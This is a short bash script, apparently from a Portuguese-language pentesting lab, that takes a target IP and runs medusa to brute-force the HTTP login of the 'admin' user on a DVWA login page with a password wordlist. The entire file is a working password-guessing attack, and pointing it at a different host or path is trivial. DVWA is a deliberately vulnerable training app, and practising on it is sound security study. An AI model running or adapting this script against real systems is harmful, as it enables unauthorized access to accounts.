#!/bin/bash
ALVO=$1
if [ -z "$ALVO" ]; then
    echo "Uso: ./ataque_web.sh <IP_DO_ALVO>"
    exit 1
fi
medusa -h "$ALVO" -u admin -P ../wordlists/senhas.txt -M http -m DIR:/dvwa/login.php -m DENY-SIGNAL:"Login failed"

